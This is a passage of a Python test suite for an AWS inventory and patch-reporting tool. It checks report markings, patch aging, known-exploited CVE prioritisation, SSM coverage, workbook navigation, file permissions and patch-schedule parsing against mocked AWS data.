    from cloudsitrep.runner import ScanResult
    res = ScanResult("123456789012", "aws-us-gov", "arn:aws-us-gov:iam::123456789012:user/jdoe", ["us-gov-west-1"],
                     started=dt.datetime.now(dt.timezone.utc), finished=dt.datetime.now(dt.timezone.utc),
                     rows={"vpcs": [{"Account": "123456789012", "Region": "us-gov-west-1", "VpcId": "vpc-1"}]},
                     collectors=sel(["vpcs"]), marking="CUI", designation="Controlled by: ACME IT | POC: ops@example.mil")
    xlsx, csv_dir, js, *_ = write_all(res, tmp_path, ["xlsx", "csv", "json"], "PROD-GOV")
    wb = load_workbook(xlsx)
    for name in ("Briefing", "Summary", "Operations Checks"):
        assert wb[name]["A1"].value == "CUI"
    assert wb["Briefing"]["A2"].value.startswith("Controlled by: ACME IT")
    assert all(ws.oddHeader.center.text == "CUI" and ws.oddFooter.center.text == "CUI" for ws in wb.worksheets)
    assert {p.name: p.value for p in wb.custom_doc_props.props}["Marking"] == "CUI"
    assert (csv_dir / "_CUI - READ FIRST.txt").read_text().startswith("CUI")
    assert json.loads(js.read_text())["marking"] == "CUI"


def _ops_res(day_offset=0, extra_finding=False, kev_cve=None):
    import datetime as dt
    from cloudsitrep.registry import select as sel
    from cloudsitrep.runner import ScanResult
    started = dt.datetime(2026, 12, 1, tzinfo=dt.timezone.utc) + dt.timedelta(days=day_offset)
    ec2 = [{"Account": "123456789012", "Region": REGION, "InstanceId": "i-1", "Name": "web1", "State": "running",
            "InstanceType": "t3.small", "SSMAgent": "Online"}]
    if extra_finding:
        ec2.append({"Account": "123456789012", "Region": REGION, "InstanceId": "i-2", "Name": "old", "State": "running",
                    "InstanceType": "m4.large", "SSMAgent": "Online"})
    pc = [{"Account": "123456789012", "Region": REGION, "InstanceId": i["InstanceId"], "InstanceName": i["Name"],
           "PatchStatus": "Non-compliant", "MissingCount": 1, "FailedCount": 0, "CriticalMissing": 1,
           "SecurityMissing": 1, "LastOperation": "Scan", "LastOperationEnd": started} for i in ec2]
    pd = [{"Account": "123456789012", "Region": REGION, "InstanceId": "i-1", "InstanceName": "web1", "State": "Missing",
           "Title": "openssl-3.0.7-27", "KBId": "openssl-3.0.7-27", "Classification": "Security",
           "Severity": "Critical", "CVEs": kev_cve or "CVE-2026-0001"}]
    return ScanResult("123456789012", "aws", "arn:aws:iam::123456789012:user/jdoe", [REGION],
                      started=started, finished=started,
                      rows={"ec2_instances": ec2, "patch_compliance": pc, "patch_details": pd},
                      collectors=sel(["ec2_instances", "patch_compliance", "patch_details"]))


def test_history_changes_and_patch_aging(tmp_path):
    from cloudsitrep.history import apply_history
    from cloudsitrep.output import write_all
    hist = tmp_path / "hist"
    first = _ops_res()
    apply_history(first, hist)
    wb = load_workbook(write_all(first, tmp_path / "a", ["xlsx"], "T")[0])
    text = " ".join(str(c.value) for r in wb["Briefing"].iter_rows() for c in r if c.value)
    assert "First report" in text and "Changes" in wb.sheetnames
    snap = next(hist.glob("aws-123456789012.json"))
    assert POSIX_MODES is False or oct(snap.stat().st_mode)[-3:] == "600"

    second = _ops_res(day_offset=40, extra_finding=True)
    apply_history(second, hist)
    assert second.rows["patch_details"][0]["DaysMissing"] == 40          # first seen 40 days earlier
    from cloudsitrep.opschecks import run_ops_checks
    findings, _ = run_ops_checks(second)
    assert any(f.check == "Critical or security patch missing over 30 days" and f.resource == "i-1" for f in findings)
    wb = load_workbook(write_all(second, tmp_path / "b", ["xlsx"], "T")[0])
    ch = [r for r in wb["Changes"].iter_rows(values_only=True)]
    new_rows = [r for r in ch if r and r[2] == "i-2"]
    assert new_rows, "the new m4 instance's findings are listed as new"
    brief = {r[0]: r for r in wb["Briefing"].iter_rows(values_only=True) if r and r[0]}
    assert brief["Instances in patch scope"][1:4] == (2, 1, "+1")
    assert any("Patch compliance trend" == k for k in brief)


def test_known_exploited_patches_lead(tmp_path):
    from cloudsitrep.kev import catalog
    from cloudsitrep.opschecks import run_ops_checks
    from cloudsitrep.output import write_all
    kev_cve = sorted(catalog())[0]
    res = _ops_res(kev_cve=f"CVE-2026-0001,{kev_cve}")
    findings, _ = run_ops_checks(res)
    assert findings[0].check == "Missing patch fixes a known-exploited CVE (CISA KEV)" and kev_cve in findings[0].detail
    wb = load_workbook(write_all(res, tmp_path, ["xlsx"], "T")[0])
    mp = wb["Missing Patches"]
    hdr = [c.value for c in mp[2]]
    assert mp.cell(row=3, column=hdr.index("KnownExploited") + 1).value == kev_cve
    pc = wb["Patch Compliance"]
    phdr = [c.value for c in pc[2]]
    assert pc.cell(row=3, column=phdr.index("KnownExploitedMissing") + 1).value == 1


@mock_aws
def test_multi_account_sitrep(tmp_path, capsys):
    iam = boto3.client("iam")
    trust = json.dumps({"Version": "2012-10-17", "Statement": [{"Effect": "Allow", "Principal": {"AWS": "*"},
                                                                "Action": "sts:AssumeRole"}]})
    iam.create_role(RoleName="CloudSitrepReadOnly", AssumeRolePolicyDocument=trust)
    boto3.client("ec2", region_name=REGION).create_vpc(CidrBlock="10.1.0.0/16")
    rc = main(["scan", "-r", REGION, "-s", "vpcs", "--accounts", "123456789012,111111111111",
               "-o", str(tmp_path), "-q", "--no-zip", "-f", "xlsx,json"])
    out = capsys.readouterr().out.strip().splitlines()
    doc = json.loads(Path(next(o for o in out if o.endswith(".json"))).read_text())
    accounts = {r["Account"] for r in doc["resources"]["vpcs"]}
    assert accounts == {"123456789012", "111111111111"} and rc in (0, 3)
    assert doc["marking"] == "FOR INTERNAL USE ONLY"


def test_generic_partition_home_region():
    from cloudsitrep.session import AwsContext
    ctx = AwsContext.__new__(AwsContext)
    import boto3 as b3
    ctx.session = b3.Session(region_name="us-east-1")
    for part, expected in (("aws-iso", "us-iso-east-1"), ("aws-iso-b", "us-isob-east-1"), ("aws-us-gov", "us-gov-west-1")):
        ctx.partition = part
        assert ctx._default_home_region() == expected
    ctx.partition = "aws-iso-f"
    region = ctx._default_home_region()
    assert region in ctx.session.get_available_regions("ec2", partition_name="aws-iso-f") or region == "us-east-1"


def test_policy_files_match_generator(capsys):
    root = Path(__file__).resolve().parent.parent
    for args, name in ((["policy"], "cloudsitrep-readonly.json"), (["policy", "--hub"], "cloudsitrep-hub.json"),
                       (["policy", "--member-role-template"], "cloudsitrep-member-role.cfn.json")):
        main(args)
        assert json.loads(capsys.readouterr().out) == json.loads((root / "policies" / name).read_text()), name


@pytest.mark.skipif(not hasattr(__import__("sys"), "stdlib_module_names"), reason="needs Python 3.10+")
def test_dependency_gate():
    """Stay lightweight: only boto3/botocore and openpyxl at runtime; everything else is stdlib."""
    import ast
    import sys
    root = Path(__file__).resolve().parent.parent
    text = (root / "pyproject.toml").read_text()
    deps = text.split("dependencies = [", 1)[1].split("]", 1)[0]
    names = {d.strip().strip('"').split(">")[0].split("=")[0].split(";")[0].strip() for d in deps.split(",") if d.strip()}
    assert names == {"boto3", "openpyxl", "urllib3"}, names
    allowed = {"boto3", "botocore", "openpyxl", "cloudsitrep"} | set(sys.stdlib_module_names)
    for py in (root / "cloudsitrep").rglob("*.py"):
        for node in ast.walk(ast.parse(py.read_text())):
            mods = [a.name for a in node.names] if isinstance(node, ast.Import) else \
                   [node.module] if isinstance(node, ast.ImportFrom) and node.level == 0 and node.module else []
            for m in mods:
                assert m.split(".")[0] in allowed, f"{py.name} imports {m}"


@mock_aws
def test_download_banner_shows_full_path(tmp_path, monkeypatch, capsys):
    monkeypatch.setenv("AWS_EXECUTION_ENV", "CloudShell")
    monkeypatch.chdir(tmp_path)
    rc = main(["scan", "-r", REGION, "-s", "vpcs", "-o", "output", "-n", "PROD"])   # relative -o, like a git clone
    out, err = capsys.readouterr()
    zpath = out.strip().splitlines()[-1]
    assert rc == 0 and os.path.isabs(zpath)
    assert Path(zpath).parent == Path(os.path.realpath(tmp_path / "output")) and Path(zpath).exists()
    banner = err[err.index(" Download:"):]
    assert f" Download:   {zpath}" in banner
    assert "CloudShell: Actions -> Download file -> paste the full path above" in banner
    assert err.rstrip().endswith("=" * 72)                       # the banner is the last thing printed


def test_ssm_managed_and_not_managed(tmp_path):
    import datetime as dt
    from cloudsitrep.collectors.software import ssm_managed_nodes
    from cloudsitrep.output import write_all
    from cloudsitrep.registry import select as sel
    from cloudsitrep.runner import ScanResult
    ctx = _stubbed_ctx({"ssm": [("describe_instance_information", {"InstanceInformationList": [
        {"InstanceId": "i-0aaaaaaaaaaaaaaa1", "PingStatus": "Online", "AgentVersion": "3.3.1", "IsLatestVersion": True,
         "PlatformName": "Amazon Linux", "PlatformVersion": "2023", "ComputerName": "ip-10-0-0-1"},
        {"InstanceId": "i-0aaaaaaaaaaaaaaa2", "PingStatus": "ConnectionLost", "AgentVersion": "3.1.0",
         "IsLatestVersion": False},
        {"InstanceId": "mi-0bbbbbbbbbbbbbbb1", "PingStatus": "Online", "IamRole": "SSMServiceRole",
         "ComputerName": "onprem-db"}]})]})
    nodes = ssm_managed_nodes(ctx)
    assert [n["NodeType"] for n in nodes] == ["EC2", "EC2", "Hybrid / on-premises"]
    for n in nodes:
        n.update(Account="123456789012", Region=REGION)
    ec2 = [{"Account": "123456789012", "Region": REGION, "InstanceId": iid, "Name": name, "State": state,
            "IamInstanceProfile": prof, "OS": "RHEL 9"}
           for iid, name, state, prof in (("i-0aaaaaaaaaaaaaaa1", "web1", "running", "SSMCore"),
                                          ("i-0aaaaaaaaaaaaaaa2", "web2", "running", "SSMCore"),
                                          ("i-0ccccccccccccccc1", "noprofile", "running", ""),
                                          ("i-0ccccccccccccccc2", "hasprofile", "running", "AppRole"),
                                          ("i-0ccccccccccccccc3", "parked", "stopped", ""),
                                          ("i-0ccccccccccccccc4", "otherregion", "running", ""))]
    ec2[-1]["Region"] = "us-west-2"
    now = dt.datetime.now(dt.timezone.utc)
    res = ScanResult("123456789012", "aws", "arn:aws:iam::123456789012:user/jdoe", [REGION, "us-west-2"],
                     started=now, finished=now, rows={"ec2_instances": ec2, "ssm_managed_nodes": nodes},
                     collectors=sel(["ec2_instances", "ssm_managed_nodes"]),
                     errors=[{"Account": "123456789012", "Collector": "ssm_managed_nodes", "Region": "us-west-2",
                              "Severity": "error", "Code": "AccessDenied", "Message": "denied"}])
    wb = load_workbook(write_all(res, tmp_path, ["xlsx"], "T")[0])
    names = wb.sheetnames
    assert names.index("SSM Managed") + 1 == names.index("SSM Not Managed") < names.index("EC2 Instances")
    m = [dict(zip([c.value for c in wb["SSM Managed"][2]], r)) for r in wb["SSM Managed"].iter_rows(min_row=3, values_only=True)]
    assert [(r["InstanceId"], r["Health"]) for r in m][0] == ("i-0aaaaaaaaaaaaaaa2", "Offline - agent not checking in")
    assert {r["Name"] for r in m} == {"web1", "web2", "onprem-db"}
    u = {r[1]: r for r in wb["SSM Not Managed"].iter_rows(min_row=3, values_only=True)}
    hdr = [c.value for c in wb["SSM Not Managed"][2]]
    cause = {k: v[hdr.index("LikelyCause")] for k, v in u.items()}
    assert set(u) == {"i-0ccccccccccccccc1", "i-0ccccccccccccccc2", "i-0ccccccccccccccc3", "i-0ccccccccccccccc4"}
    assert cause["i-0ccccccccccccccc1"] == "No IAM instance profile"
    assert "AppRole" in cause["i-0ccccccccccccccc2"]
    assert cause["i-0ccccccccccccccc3"].startswith("Instance is stopped")
    assert u["i-0ccccccccccccccc4"][0] == "Unknown (SSM data unreadable)"      # never "not managed" on a denied read
    summary = " ".join(str(c.value) for r in wb["Summary"].iter_rows() for c in r if c.value)
    assert "3 managed (1 offline); 3 EC2 instances not managed (2 running); 1 unknown" in summary
    # instance IDs open the instance's row on EC2 Instances, and top actions open their findings
    ec2_ws = wb["EC2 Instances"]
    ec2_row = {r[[c.value for c in ec2_ws[2]].index("InstanceId")].value: r[0].row for r in ec2_ws.iter_rows(min_row=3)}
    for r in wb["SSM Not Managed"].iter_rows(min_row=3):
        cell = r[hdr.index("InstanceId")]
        assert cell.hyperlink.location == f"'EC2 Instances'!A{ec2_row[cell.value]}"



def test_briefing_workbook_guide_and_back_links(tmp_path):
    import datetime as dt
    from cloudsitrep.output import SECTIONS, write_all
    from cloudsitrep.registry import select as sel
    from cloudsitrep.runner import ScanResult
    ec2 = [{"Account": "123456789012", "Region": REGION, "InstanceId": "i-0aaaaaaaaaaaaaaa1", "Name": "web1",
            "State": "running", "OS": "RHEL 9"}]
    now = dt.datetime.now(dt.timezone.utc)
    res = ScanResult("123456789012", "aws", "arn:aws:iam::123456789012:user/jdoe", [REGION],
                     started=now, finished=now, rows={"ec2_instances": ec2, "vpcs": [], "patch_compliance": []},
                     collectors=sel(["ec2_instances", "vpcs", "patch_compliance"]), marking="COMPANY CONFIDENTIAL")
    wb = load_workbook(write_all(res, tmp_path, ["xlsx"], "T")[0])
    br = wb["Briefing"]
    rows = list(br.iter_rows())
    assert not any(r[0].value in ("WORKBOOK GUIDE", "Sheets and sections") for r in rows)   # the guide lives on the Summary
    sm = wb["Summary"]
    srows = list(sm.iter_rows())
    start = next(i for i, r in enumerate(srows) if r[0].value == "Sheets and sections")
    guide = srows[start + 3:]
    colours = {name: tab for name, tab, _, _ in SECTIONS}
    sections = [r for r in guide if r[0].value in colours]
    assert [r[0].value for r in sections][:3] == ["Overview", "Patching", "Lifecycle"]
    for r in sections:                                     # legend: the cell carries the tab colour
        assert r[0].fill.fgColor.rgb.endswith(colours[r[0].value])
        assert r[3].value                                   # and a description
    # every sheet is listed once, linked, described, and grouped under its section (collapsed)
    listed = {r[0].value: r for r in guide if r[0].hyperlink is not None}
    assert set(listed) == set(wb.sheetnames)
    assert br.max_row < 80 and br.page_setup.fitToHeight == 1 and br.page_setup.fitToWidth == 1
    ec2_row = listed["EC2 Instances"]
    assert ec2_row[0].hyperlink.location == "'EC2 Instances'!A1"
    assert "EC2 instance" in ec2_row[3].value
    dims = sm.row_dimensions[ec2_row[0].row]
    assert dims.outlineLevel == 1 and dims.hidden
    assert sm.sheet_properties.outlinePr.summaryBelow is False
    # every other sheet links back to the Briefing from its banner row
    for name in wb.sheetnames:
        if name != "Briefing":
            ws = wb[name]
            cell = next(c for c in ws[1] if c.value == "< Briefing")
            assert cell.hyperlink.location == "'Briefing'!A1", name
            if ws["A1"].value == "COMPANY CONFIDENTIAL":
                assert cell.column == 9
            i = wb.sheetnames.index(name)
            nav = {c.value: c.hyperlink.location for c in ws[1] if c.hyperlink is not None}
            assert nav["< Previous"] == f"'{wb.sheetnames[i - 1]}'!A1"
            if i + 1 < len(wb.sheetnames):
                assert nav["Next >"] == f"'{wb.sheetnames[i + 1]}'!A1"
    assert "Compute: sheet 2 of 2" in [c.value for c in wb["EC2 Instances"][1]]   # OS Summary, EC2 Instances
    # key figures on the Briefing open the sheet behind them
    figs = {r[0].value: r[0].hyperlink.location for r in rows if r[0].hyperlink is not None}
    assert figs["High findings"] == "'Operations Checks'!A1"
    assert figs["Scan status"] == "'Summary'!A1"
    # top actions open their first finding on Operations Checks
    actions = [r[0] for r in br.iter_rows() if r[0].hyperlink is not None
               and r[0].hyperlink.location.startswith("'Operations Checks'!A") and r[0].hyperlink.location != "'Operations Checks'!A1"]
    assert actions
    ops_ws = wb["Operations Checks"]
    for a in actions:
        row = int(a.hyperlink.location.split("!A")[1])
        assert a.value in [c.value for c in ops_ws[row]]
    # guide shows each sheet's size
    assert listed["EC2 Instances"][1].value == "1 row"
    assert "VPCs" not in listed                    # nothing found: no sheet, named on the Summary instead
    assert "VPCs" in " ".join(str(r[0].value) for r in wb["Summary"].iter_rows() if r[0].value)


def test_patch_compliance_matches_aws_states():
    """AWS calls INSTALLED_PENDING_REBOOT, INSTALLED_REJECTED and security non-compliant NON_COMPLIANT
    (patch-manager-compliance-states). The 12.15 review's harness case must not read 100%."""
    import datetime as dt
    from cloudsitrep.opschecks import run_ops_checks
    from cloudsitrep.patching import dashboard, status_rows
    from cloudsitrep.registry import select as sel
    from cloudsitrep.runner import ScanResult
    base = {"Region": REGION, "PatchStatus": "Compliant", "MissingCount": 0, "FailedCount": 0,
            "InstalledPendingReboot": 0, "InstalledRejected": 0, "CriticalMissing": 0, "SecurityMissing": 0,
            "OtherNonCompliant": 0, "LastOperationEnd": dt.datetime.now(dt.timezone.utc)}
    pc = [dict(base, InstanceId="i-reboot", InstalledPendingReboot=2),
          dict(base, InstanceId="i-ok"),
          dict(base, InstanceId="i-rejected", InstalledRejected=1),
          dict(base, InstanceId="i-secavail", SecurityMissing=3)]
    ec2 = [{"Account": "123456789012", "Region": REGION, "InstanceId": p["InstanceId"], "Name": p["InstanceId"],
            "State": "running"} for p in pc]
    now = dt.datetime.now(dt.timezone.utc)
    res = ScanResult("123456789012", "aws", "arn:aws:iam::123456789012:user/x", [REGION], started=now, finished=now,
                     rows={"ec2_instances": ec2, "patch_compliance": pc},
                     collectors=sel(["ec2_instances", "patch_compliance"]))
    st = {r["InstanceId"]: r for r in status_rows(res)}
    assert st["i-reboot"]["PatchStatus"] == "Reboot pending"
    assert st["i-ok"]["PatchStatus"] == "Compliant"
    assert st["i-rejected"]["PatchStatus"] == "Non-compliant" and "rejected" in st["i-rejected"]["Why"]
    assert st["i-secavail"]["PatchStatus"] == "Non-compliant" and "security" in st["i-secavail"]["Why"]
    assert dashboard(res)["compliance_pct"] == 25          # 1 of 4, not 100
    got = {(f.check, f.resource) for f in run_ops_checks(res)[0]}
    assert ("Rejected patch installed", "i-rejected") in got
    assert ("Non-compliant patches not counted as missing", "i-secavail") in got


@mock_aws
def test_menu_cui_opt_in(tmp_path, monkeypatch, menu_env):
    """Choosing CUI in the menu's classification question marks the report CUI."""
    answers = iter(["4", "1", "n", "1", "1", str(tmp_path), "TestSystem", "n", "2", "Acme Corp", "", ""])
    monkeypatch.setattr("builtins.input", lambda *_: next(answers))
    import cloudsitrep.cli as cli
    real = cli.run_scan
    monkeypatch.setattr(cli, "run_scan", lambda aws, cols, regions, **kw: real(aws, cols[:1], regions[:1], **kw))
    assert main([]) == 0
    import zipfile
    with zipfile.ZipFile(next(tmp_path.glob("*.zip"))) as z:
        z.extractall(tmp_path / "x")
    wb = load_workbook(_main_workbook(tmp_path / "x"))
    assert wb["Summary"]["A1"].value == "CUI"
    assert "Controlled by: ACME CORP" in " ".join(str(c.value) for r in wb["Summary"].iter_rows(max_row=3)
                                                 for c in r if c.value)


def test_partial_run_does_not_resolve_findings_or_reset_aging(tmp_path):
    """12.15 review 2.3: a region that can't be read must not close findings or restart patch aging."""
    from cloudsitrep.history import apply_history, changes
    from cloudsitrep.opschecks import run_ops_checks
    from cloudsitrep.output import write_all
    from cloudsitrep.patching import status_rows
    hist = tmp_path / "hist"
    first = _ops_res()
    apply_history(first, hist)
    write_all(first, tmp_path / "a", ["xlsx"], "T")
    before = {(f.check, f.resource) for f in run_ops_checks(first)[0]}
    assert ("Missing critical or security patches", "i-1") in before

    # 20 days later the region is throttled: Patch Manager data can't be read at all
    partial = _ops_res(day_offset=20)
    partial.rows["patch_compliance"], partial.rows["patch_details"] = [], []
    partial.errors = [{"Account": "123456789012", "Collector": k, "Region": REGION, "Severity": "error",
                       "Code": "ThrottlingException", "Message": "Rate exceeded"}
                      for k in ("patch_compliance", "patch_details")]
    apply_history(partial, hist)
    findings, checks = run_ops_checks(partial)
    chg = changes(partial, findings, status_rows(partial), {}, checks=checks)
    assert not [f for f in chg["resolved"] if f["resource"] == "i-1" and f["category"] == "Patching"]
    assert ("Missing critical or security patches", "i-1") in {(f["check"], f["resource"]) for f in chg["not_rechecked"]}
    assert not [s for s in chg["status"] if s["InstanceId"] == "i-1"]       # Unknown is not a status change
    wb = load_workbook(write_all(partial, tmp_path / "b", ["xlsx"], "T")[0])
    text = " ".join(str(c.value) for r in wb["Changes"].iter_rows() for c in r if c.value)
    assert "Not re-checked this run" in text
    assert "not re-checked" in " ".join(str(c.value) for r in wb["Briefing"].iter_rows() for c in r if c.value)

    # next full run, 40 days after the first: the patch is 40 days old, not 20, and nothing is "new"
    third = _ops_res(day_offset=40)
    apply_history(third, hist)
    assert third.rows["patch_details"][0]["DaysMissing"] == 40
    findings, checks = run_ops_checks(third)
    chg = changes(third, findings, status_rows(third), {}, checks=checks)
    assert not [f for f in chg["new"] if f.resource == "i-1" and f.check == "Missing critical or security patches"]


def test_review_small_items(tmp_path, monkeypatch):
    """12.15 review 2.4: AuthFailure is an error, a bad KEV file is loud, SCP-blocked regions are separate."""
    import datetime as dt
    from cloudsitrep import kev
    from cloudsitrep.opschecks import run_ops_checks
    from cloudsitrep.patching import enrich
    from cloudsitrep.registry import select as sel
    from cloudsitrep.runner import NOT_AVAILABLE, ScanResult, mark_policy_blocked, scan_status
    assert "AuthFailure" not in NOT_AVAILABLE
    # a mistyped CLOUDSITREP_KEV_FILE is a scan error, and the KEV check says it wasn't checked
    monkeypatch.setenv("CLOUDSITREP_KEV_FILE", str(tmp_path / "nope.csv"))
    kev.catalog.cache_clear()
    try:
        res = _ops_res()
        enrich(res)
        assert any(e["Collector"] == "kev" and e["Severity"] == "error" for e in res.errors)
        assert scan_status(res) == "Partial"
        checks = {c.check: c for c in run_ops_checks(res)[1]}
        assert "KEV catalog unreadable" in checks["Missing patch fixes a known-exploited CVE (CISA KEV)"].not_checked
    finally:
        monkeypatch.delenv("CLOUDSITREP_KEV_FILE")
        kev.catalog.cache_clear()
    # every regional collector denied by an SCP in eu-west-3 -> policy-blocked, scan stays Complete
    now = dt.datetime.now(dt.timezone.utc)
    cols = sel(["vpcs", "ec2_instances"])
    res = ScanResult("123456789012", "aws", "arn", [REGION, "eu-west-3"], started=now, finished=now,
                     rows={"vpcs": [{"Account": "123456789012", "Region": REGION, "VpcId": "vpc-1"}],
                           "ec2_instances": []}, collectors=cols)
    msg = ("User is not authorized to perform: ec2:DescribeVpcs with an explicit deny in a service control policy")
    res.errors = [{"Account": "123456789012", "Collector": c.key, "Region": "eu-west-3", "Severity": "error",
                   "Code": "UnauthorizedOperation", "Message": msg} for c in cols]
    assert mark_policy_blocked(res) == ["eu-west-3"] and scan_status(res) == "Complete"
    # one denied call in a region that otherwise works is still a real gap
    res.errors = [{"Account": "123456789012", "Collector": "vpcs", "Region": REGION, "Severity": "error",
                   "Code": "AccessDenied", "Message": msg}]
    assert mark_policy_blocked(res) == [] and scan_status(res) == "Partial"


@mock_aws
def test_outputs_owner_only_without_zip(tmp_path):
    """12.15 review: pip install + --no-zip must also write owner-only files."""
    import stat
    os.umask(0o022)
    rc = main(["scan", "-r", REGION, "-s", "vpcs", "-o", str(tmp_path), "-q", "--no-zip", "-f", "xlsx,csv,json"])
    assert rc in (0, 3)
    files = [p for p in tmp_path.rglob("*") if p.is_file()]
    assert files
    for p in files:
        assert POSIX_MODES is False or stat.S_IMODE(p.stat().st_mode) & 0o077 == 0, p


def test_schedule_next_run_expressions():
    import datetime as dt
    from cloudsitrep.schedule import next_run
    t = dt.datetime(2026, 12, 15, 16, 0, tzinfo=dt.timezone.utc)          # a Tuesday
    assert next_run("cron(0 2 ? * SUN *)", t) == dt.datetime(2026, 12, 20, 2, 0, tzinfo=dt.timezone.utc)
    assert next_run("cron(30 23 ? * TUE#2 *)", t) is None                 # unsupported -> unknown, not wrong
    assert next_run("cron(0 4 15 * ? *)", t) == dt.datetime(2027, 1, 15, 4, 0, tzinfo=dt.timezone.utc)
    assert next_run("rate(1 day)", t, last=t - dt.timedelta(hours=3)) == t + dt.timedelta(hours=21)
    assert next_run("rate(30 days)", t) == t + dt.timedelta(days=30)
    assert next_run("cron(0 6 * * ? *)", t) == dt.datetime(2026, 12, 16, 6, 0, tzinfo=dt.timezone.utc)


def test_patch_schedule_coverage_and_gaps():
    import datetime as dt
    from cloudsitrep.opschecks import run_ops_checks
    from cloudsitrep.registry import select as sel
    from cloudsitrep.runner import ScanResult
    from cloudsitrep.schedule import coverage_rows
    now = dt.datetime(2026, 12, 15, 16, 0, tzinfo=dt.timezone.utc)
    A = "123456789012"

    def inst(iid, **tags):
        return {"Account": A, "Region": REGION, "InstanceId": iid, "Name": iid, "State": "running", "_tags": tags}
    ec2 = [inst("i-web", PatchGroup="web"), inst("i-db", Env="prod"), inst("i-lost"), inst("i-scanonly", Env="dev")]
    pc = [{"Account": A, "Region": REGION, "InstanceId": i["InstanceId"], "PatchStatus": "Non-compliant",
           "MissingCount": 4, "FailedCount": 0, "LastOperationEnd": now} for i in ec2]
    scheds = [
        {"Account": A, "Region": REGION, "Type": "Maintenance window", "Name": "Sunday patching", "Enabled": True,
         "Schedule": "cron(0 2 ? * SUN *)", "NextRun": "2026-12-20T02:00Z", "Timezone": "UTC", "Patching": True, "Id": "mw-1",
         "_runs": [{"targets": [[{"Key": "tag:PatchGroup", "Values": ["web"]}],
                                [{"Key": "InstanceIds", "Values": ["i-db"]}]],
                    "operation": "Install", "reboot": "RebootIfNeeded", "readable": True}]},
        {"Account": A, "Region": REGION, "Type": "State Manager association", "Name": "daily-scan", "Enabled": True,
         "Schedule": "rate(1 day)", "Patching": True, "Id": "assoc-1",
         "_runs": [{"targets": [[{"Key": "tag:Env", "Values": ["dev", "prod"]}]], "operation": "Scan",
                    "reboot": "NoReboot", "readable": True, "last": now - dt.timedelta(hours=2)}]},
    ]
    res = ScanResult(A, "aws", "arn", [REGION], started=now, finished=now,
                     rows={"ec2_instances": ec2, "patch_compliance": pc, "patch_schedules": scheds},
                     collectors=sel(["ec2_instances", "patch_compliance", "patch_schedules"]))
    cov = {r["InstanceId"]: r for r in coverage_rows(res)}
    assert cov["i-web"]["Coverage"] == "Installs" and cov["i-web"]["NextInstall"] == "2026-12-20 02:00 UTC"
    assert cov["i-web"]["Reboots"] == "Yes (if needed)"
    assert cov["i-db"]["Coverage"] == "Installs" and cov["i-db"]["NextScan"] == "2026-12-16 14:00 UTC"
    assert cov["i-scanonly"]["Coverage"] == "Scan only" and cov["i-scanonly"]["Gap"]
    assert cov["i-lost"]["Coverage"] == "Not scheduled" and cov["i-lost"]["Gap"]
    assert [r["InstanceId"] for r in coverage_rows(res)][:2] == ["i-scanonly", "i-lost"] or \
        {r["InstanceId"] for r in coverage_rows(res)[:2]} == {"i-scanonly", "i-lost"}
    got = {(f.check, f.resource) for f in run_ops_checks(res)[0]}
    assert ("Missing patches and no schedule installs them", "i-lost") in got
    assert ("Missing patches and no schedule installs them", "i-scanonly") in got
    assert ("Missing patches and no schedule installs them", "i-web") not in got
    # schedule data unreadable in the region: Unknown, never "Not scheduled"
    res.errors = [{"Account": A, "Collector": "patch_schedules", "Region": REGION, "Severity": "error",
                   "Code": "AccessDeniedException", "Message": "denied"}]
    assert coverage_rows(res)[0]["Coverage"] in ("Installs", "Unknown (schedule data unreadable)")
    assert {r["InstanceId"]: r for r in coverage_rows(res)}["i-lost"]["Coverage"].startswith("Unknown")


def _next_install_for(window_next, tz):
    """One instance covered by a maintenance window (given NextRun/Timezone) and a daily install association
    that next runs at 2026-12-20 05:00 UTC; returns the instance's NextInstall."""
    import datetime as dt
    from cloudsitrep.registry import select as sel
    from cloudsitrep.runner import ScanResult
    from cloudsitrep.schedule import coverage_rows
    now = dt.datetime(2026, 12, 15, 16, 0, tzinfo=dt.timezone.utc)
    A = "123456789012"
    ec2 = [{"Account": A, "Region": REGION, "InstanceId": "i-1", "Name": "i-1", "State": "running", "_tags": {}}]
    run = {"targets": [[{"Key": "InstanceIds", "Values": ["i-1"]}]], "operation": "Install",
           "reboot": "NoReboot", "readable": True}
    scheds = [
        {"Account": A, "Region": REGION, "Type": "Maintenance window", "Name": "mw", "Enabled": True,
         "Schedule": "cron(0 2 ? * SUN *)", "NextRun": window_next, "Timezone": tz, "Patching": True, "Id": "mw-1",
         "_runs": [dict(run)]},
        {"Account": A, "Region": REGION, "Type": "State Manager association", "Name": "assoc", "Enabled": True,
         "Schedule": "rate(1 day)", "Patching": True, "Id": "assoc-1",
         "_runs": [dict(run, last=dt.datetime(2026, 12, 19, 5, 0, tzinfo=dt.timezone.utc))]},
    ]
    res = ScanResult(A, "aws", "arn", [REGION], started=now, finished=now,
                     rows={"ec2_instances": ec2, "patch_schedules": scheds},
                     collectors=sel(["ec2_instances", "patch_schedules"]))
    return coverage_rows(res)[0]["NextInstall"]


def test_earliest_next_install_compares_real_times_across_time_zones():
    try:
        from zoneinfo import ZoneInfo
        ZoneInfo("America/New_York")
    except Exception:
        pytest.skip("no IANA time zone data on this machine")
    # window 02:00 New York = 07:00 UTC, later than the association's 05:00 UTC (a string min() gets this wrong)
    assert _next_install_for("2026-12-20T02:00", "America/New_York") == "2026-12-20 05:00 UTC"


def test_earliest_next_install_handles_offsets_and_unreadable_times():
    # an explicit offset needs no zoneinfo: 02:00-05:00 is 07:00 UTC, so the association (05:00 UTC) is first
    assert _next_install_for("2026-12-20T02:00-05:00", "America/New_York") == "2026-12-20 05:00 UTC"
    # a "Z" time earlier than the association: the window wins
    assert _next_install_for("2026-12-20T02:00Z", "UTC") == "2026-12-20 02:00 UTC"
    # unreadable time: sorts after the known one instead of winning on its string
    assert _next_install_for("not a time", "UTC") == "2026-12-20 05:00 UTC"


def test_fix_first_ranks_exploited_and_exposed(tmp_path):
    import datetime as dt
    from cloudsitrep.fixfirst import fix_first_rows
    from cloudsitrep.kev import catalog
    from cloudsitrep.output import write_all
    from cloudsitrep.registry import select as sel
    from cloudsitrep.runner import ScanResult
    A, now = "123456789012", dt.datetime(2026, 12, 15, tzinfo=dt.timezone.utc)
    kev_cve = sorted(catalog())[0]

    def inst(iid, **kw):
        return {"Account": A, "Region": REGION, "InstanceId": iid, "Name": iid, "State": "running",
                "SecurityGroups": "", "IMDSv2Required": True, **kw}
    ec2 = [inst("i-internal-kev"), inst("i-exposed-kev", PublicIp="3.3.3.3", SecurityGroups="sg-open",
                                        IMDSv2Required=False),
           inst("i-exposed-clean", PublicIp="4.4.4.4"), inst("i-minor")]
